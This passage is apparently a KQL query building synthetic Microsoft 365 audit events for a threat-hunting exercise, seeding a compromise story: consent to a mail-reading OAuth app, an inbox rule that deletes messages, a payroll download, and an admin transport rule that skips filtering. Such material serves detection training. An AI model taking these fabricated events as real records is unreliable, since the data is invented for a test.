        176.9, "Microsoft 365", "Consent to application.", "maya.chen", "203.0.113.77", "NL", "Example Hosting", "Mail Backup Pro", "app-mailbackup", false, "[\"ActionType\",\"ISP\",\"CountryCode\"]", "{\"ActionType\":\"-1\",\"ISP\":\"2\"}", "{\"Scopes\":\"Mail.ReadWrite Mail.Send offline_access\"}",
        130.4, "Microsoft Exchange Online", "New-InboxRule", "maya.chen", "203.0.113.77", "NL", "Example Hosting", ".", "", false, "[\"ActionType\",\"ISP\",\"CountryCode\"]", "{\"ActionType\":\"-1\"}", "{\"Parameters\":[{\"Name\":\"DeleteMessage\",\"Value\":\"True\"}]}",
        46.7, "Microsoft SharePoint Online", "FileDownloaded", "maya.chen", "203.0.113.77", "NL", "Example Hosting", "Payroll-2026.xlsx", "", false, "[\"ISP\",\"CountryCode\",\"ObjectName\"]", "{\"ISP\":\"5\"}", "{\"SensitivityLabel\":\"Highly Confidential\"}",
        2.2, "Microsoft Entra ID", "Add member to role.", "tom.reyes", "203.0.113.77", "NL", "Example Hosting", "svc-report@example.com", "", true, "[\"ISP\",\"CountryCode\"]", "{\"ISP\":\"-1\"}", "{}",
        74.0, "Microsoft Exchange Online", "New-TransportRule", "tom.reyes", "198.18.202.12", "GB", "Example Broadband", "Company news skips filtering", "", true, "[\"ActionType\"]", "{\"ActionType\":\"-1\"}", "{}",
        52.0, "Microsoft SharePoint Online", "SharingPolicyChanged", "tom.reyes", "198.18.202.12", "GB", "Example Broadband", "Anyone links allowed on Marketing", "", true, "[\"ActionType\"]", "{\"ActionType\":\"210\"}", "{}",
        140.0, "Microsoft Exchange Online", "Add-MailboxPermission", "tom.reyes", "198.18.202.12", "GB", "Example Broadband", "hana.sato", "", true, "[]", "{}", "{}",
        262.0, "Microsoft Teams", "UserLoggedIn", "omar.haddad", "198.18.90.4", "ES", "Example Hotel Wi-Fi", "", "", false, "[\"ISP\",\"CountryCode\"]", "{\"ISP\":\"-1\",\"CountryCode\":\"41\"}", "{}"]
        | project TimeGenerated = T0 - Hours * 1h, App, ActionType, Who, Ip, CountryCode, ISP, Object, OAuthAppId, Admin, Uncommon, Last, Raw, External = false),
    (range N from 1 to 74 step 1
        | extend P = toint(hash(strcat("share", N), 120)), Kind = toint(N % 6)
        | project TimeGenerated = T0 - N * 4.4h, App = iff(N % 2 == 0, "Microsoft SharePoint Online", "Microsoft OneDrive for Business"), ActionType = case(Kind == 0, "AnonymousLinkCreated", Kind == 1, "AnonymousLinkUsed", Kind == 2, "SharingInvitationCreated", Kind == 3, "SecureLinkCreated", Kind == 4, "AddedToSecureLink", "CompanyLinkCreated"), Who = iff(Kind == 1, "anonymous", SamplePerson(P)), Ip = iff(Kind == 1, "198.51.100.9", strcat("198.18.", P, ".12")), CountryCode = "GB", ISP = "Example Broadband", Object = strcat(tostring(dynamic(["Price list","Tender","Board pack","Customer export","Photos"])[toint(N / 6 % 5)]), " ", N / 6, iff(N % 4 == 0, ".xlsx", ".pdf")), OAuthAppId = "", Admin = false, Uncommon = "[]", Last = "{}", Raw = strcat("{\"TargetUserOrGroupType\":\"", iff(Kind in (2, 4), "Guest", ""), "\",\"TargetUserOrGroupName\":\"", iff(Kind in (2, 4), strcat("contact", N % 5, "@partner.example.org"), ""), "\"}"), External = Kind == 1),
    (range N from 1 to 420 step 1
        | extend Which = toint(iff(N % 7 == 0, 1, iff(N % 60 == 0, 2, 0)))
        | project TimeGenerated = T0 - N * 45m, App = "Microsoft Exchange Online", ActionType = iff(Which == 1, "MailItemsAccessed", "Send"), Who = iff(Which == 1, "maya.chen", SamplePerson(N % 25)), Ip = "192.0.2.220", CountryCode = "IE", ISP = "Example Cloud", Object = "", OAuthAppId = tostring(dynamic(["app-crm", "app-mailbackup", "app-survey"])[Which]), Admin = false, Uncommon = "[]", Last = "{}", Raw = "{}", External = false
        | where not(OAuthAppId == "app-mailbackup" and TimeGenerated < T0 - 176.9h)),
    (range N from 1 to 260 step 1
        | extend P = toint(hash(strcat("copilot", N), 60))
        | project TimeGenerated = T0 - N * 73m, App = "Microsoft 365 Copilot", ActionType = "CopilotInteraction", Who = iff(N % 26 == 3, "maya.chen", SamplePerson(P)), Ip = "192.0.2.10", CountryCode = "GB", ISP = "Example Broadband", Object = "", OAuthAppId = "", Admin = false, Uncommon = "[]", Last = "{}", Raw = strcat("{\"CopilotEventData\":{\"AppHost\":\"", tostring(dynamic(["Teams","Word","Office","Outlook"])[toint(N % 4)]), "\",\"AccessedResources\":[{\"Name\":\"", tostring(dynamic(["Budget 2027.xlsx","Payroll-2026.xlsx","Team notes.docx","Customer list.xlsx"])[toint(N % 4)]), "\",\"SensitivityLabelId\":\"", tostring(dynamic(["Confidential","Highly Confidential","","Confidential"])[toint(N % 4)]), "\"}]}}"), External = false)
    | where TimeGenerated < T0
    | project TimeGenerated, Application = App, ActionType, ActivityType = "Basic", AccountId = Who, AccountType = iff(Admin, "Admin", "Regular"), AccountDisplayName = Who, AccountObjectId = Who, IPAddress = Ip, City = "", CountryCode, ISP, UserAgent = "", IsAdminOperation = Admin, IsAnonymousProxy = false, IsExternalUser = External, ObjectName = Object, ObjectType = iff(Object has ".", "File", ""), OAuthAppId, UncommonForUser = todynamic(Uncommon), LastSeenForUser = todynamic(Last), RawEventData = todynamic(Raw), ActivityObjects = dynamic([]));
"""
